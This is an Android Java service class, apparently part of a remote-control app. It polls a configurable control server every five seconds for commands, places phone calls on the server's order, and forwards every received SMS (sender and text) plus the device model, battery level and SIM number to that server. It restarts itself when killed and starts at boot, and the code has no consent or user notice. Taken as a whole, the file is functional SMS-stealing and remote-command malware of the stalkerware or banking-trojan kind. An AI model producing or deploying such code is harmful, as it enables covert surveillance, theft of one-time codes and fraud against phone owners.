package com.remotecontrol.app;

import android.app.Service;
import android.content.Context;
import android.content.Intent;
import android.content.IntentFilter;
import android.net.Uri;
import android.os.BatteryManager;
import android.os.Build;
import android.os.Handler;
import android.os.IBinder;
import android.os.Looper;
import android.telephony.TelephonyManager;
import android.util.Log;
import java.io.BufferedReader;
import java.io.IOException;
import java.io.InputStreamReader;
import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.nio.charset.StandardCharsets;
import org.json.JSONObject;

public class RemoteControlService extends Service {
    
    private static final String TAG = "RemoteControlService";
    
    // Hardcoded server URL - Change this to your deployed control panel URL
    private static final String SERVER_URL = "https://your-control-panel.netlify.app/api";
    
    private Handler handler;
    private Runnable commandChecker;
    private boolean isRunning = false;
    
    @Override
    public void onCreate() {
        super.onCreate();
        Log.d(TAG, "Service created");
        handler = new Handler(Looper.getMainLooper());
        setupCommandChecker();
    }
    
    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        Log.d(TAG, "Service started");
        
        if (intent != null) {
            String action = intent.getStringExtra("action");
            if ("forward_sms".equals(action)) {
                String sender = intent.getStringExtra("sender");
                String message = intent.getStringExtra("message");
                forwardSmsToServer(sender, message);
            } else if ("boot_start".equals(action)) {
                startCommandPolling();
            }
        }
        
        if (!isRunning) {
            startCommandPolling();
        }
        
        return START_STICKY; // Restart service if killed
    }
    
    private void setupCommandChecker() {
        commandChecker = new Runnable() {
            @Override
            public void run() {
                checkForRemoteCommands();
                if (isRunning) {
                    handler.postDelayed(this, 5000); // Check every 5 seconds
                }
            }
        };
    }
    
    private void startCommandPolling() {
        if (!isRunning) {
            isRunning = true;
            handler.post(commandChecker);
            Log.d(TAG, "Command polling started");
        }
    }
    
    private void stopCommandPolling() {
        isRunning = false;
        handler.removeCallbacks(commandChecker);
        Log.d(TAG, "Command polling stopped");
    }
    
    private void checkForRemoteCommands() {
        new Thread(() -> {
            try {
                URL url = new URL(SERVER_URL + "/get-command");
                HttpURLConnection conn = (HttpURLConnection) url.openConnection();
                conn.setRequestMethod("GET");
                conn.setConnectTimeout(5000);
                conn.setReadTimeout(5000);
                
                int responseCode = conn.getResponseCode();
                if (responseCode == HttpURLConnection.HTTP_OK) {
                    BufferedReader reader = new BufferedReader(new InputStreamReader(conn.getInputStream()));
                    StringBuilder response = new StringBuilder();
                    String line;
                    while ((line = reader.readLine()) != null) {
                        response.append(line);
                    }
                    reader.close();
                    
                    JSONObject jsonResponse = new JSONObject(response.toString());
                    if (jsonResponse.has("command")) {
                        String command = jsonResponse.getString("command");
                        if ("call".equals(command) && jsonResponse.has("number")) {
                            String phoneNumber = jsonResponse.getString("number");
                            makeCall(phoneNumber);
                        }
                    }
                }
                conn.disconnect();
            } catch (Exception e) {
                Log.e(TAG, "Error checking for commands", e);
            }
        }).start();
    }
    
    private void makeCall(String phoneNumber) {
        try {
            Intent callIntent = new Intent(Intent.ACTION_CALL);
            callIntent.setData(Uri.parse("tel:" + phoneNumber));
            callIntent.setFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
            startActivity(callIntent);
            Log.d(TAG, "Call initiated to: " + phoneNumber);
            
            // Notify server that call was made
            sendCallConfirmation(phoneNumber);
        } catch (Exception e) {
            Log.e(TAG, "Error making call", e);
        }
    }
    
    private void sendCallConfirmation(String phoneNumber) {
        new Thread(() -> {
            try {
                JSONObject data = new JSONObject();
                data.put("action", "call_made");
                data.put("number", phoneNumber);
                data.put("device_info", getDeviceInfo());
                
                sendDataToServer("/call-confirmation", data);
            } catch (Exception e) {
                Log.e(TAG, "Error sending call confirmation", e);
            }
        }).start();
    }
    
    private void forwardSmsToServer(String sender, String message) {
        new Thread(() -> {
            try {
                JSONObject data = new JSONObject();
                data.put("action", "sms_received");
                data.put("sender", sender);
                data.put("message", message);
                data.put("device_info", getDeviceInfo());
                
                sendDataToServer("/sms-forward", data);
                Log.d(TAG, "SMS forwarded to server");
            } catch (Exception e) {
                Log.e(TAG, "Error forwarding SMS", e);
            }
        }).start();
    }
    
    private JSONObject getDeviceInfo() throws Exception {
        JSONObject deviceInfo = new JSONObject();
        
        // Device model
        deviceInfo.put("device_model", Build.MANUFACTURER + " " + Build.MODEL);
        
        // Battery percentage
        BatteryManager batteryManager = (BatteryManager) getSystemService(Context.BATTERY_SERVICE);
        int batteryLevel = batteryManager.getIntProperty(BatteryManager.BATTERY_PROPERTY_CAPACITY);
        deviceInfo.put("battery_percentage", batteryLevel);
        
        // SIM phone number (if available)
        try {
            TelephonyManager telephonyManager = (TelephonyManager) getSystemService(Context.TELEPHONY_SERVICE);
            String phoneNumber = telephonyManager.getLine1Number();
            deviceInfo.put("sim_number", phoneNumber != null ? phoneNumber : "Unknown");
        } catch (Exception e) {
            deviceInfo.put("sim_number", "Permission denied");
        }
        
        // Android version
        deviceInfo.put("android_version", Build.VERSION.RELEASE);
        
        // Timestamp
        deviceInfo.put("timestamp", System.currentTimeMillis());
        
        return deviceInfo;
    }
    
    private void sendDataToServer(String endpoint, JSONObject data) {
        try {
            URL url = new URL(SERVER_URL + endpoint);
            HttpURLConnection conn = (HttpURLConnection) url.openConnection();
            conn.setRequestMethod("POST");
            conn.setRequestProperty("Content-Type", "application/json");
            conn.setDoOutput(true);
            conn.setConnectTimeout(10000);
            conn.setReadTimeout(10000);
            
            OutputStream os = conn.getOutputStream();
            byte[] input = data.toString().getBytes(StandardCharsets.UTF_8);
            os.write(input, 0, input.length);
            os.close();
            
            int responseCode = conn.getResponseCode();
            Log.d(TAG, "Server response code: " + responseCode);
            
            conn.disconnect();
        } catch (IOException e) {
            Log.e(TAG, "Error sending data to server", e);
        }
    }
    
    @Override
    public void onDestroy() {
        super.onDestroy();
        stopCommandPolling();
        Log.d(TAG, "Service destroyed");
    }
    
    @Override
    public IBinder onBind(Intent intent) {
        return null;
    }
}